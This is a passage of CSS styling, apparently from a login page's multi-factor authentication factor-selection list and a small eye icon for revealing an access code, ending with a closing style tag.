}

div#mfa_factorSelection ul li {
   cursor: pointer;
}

div#mfa_factorSelection ul li label {
   cursor: pointer;
}

div#mfa_factorSelection li.selectFactor input[type="radio"] {
   vertical-align: middle; 
}

.changePACeyeball {
   width: 12px;
   height: 12px;
   margin-left: -20px;
   cursor: pointer;
   position: absolute;
   margin-top: 4px;
 }

</style>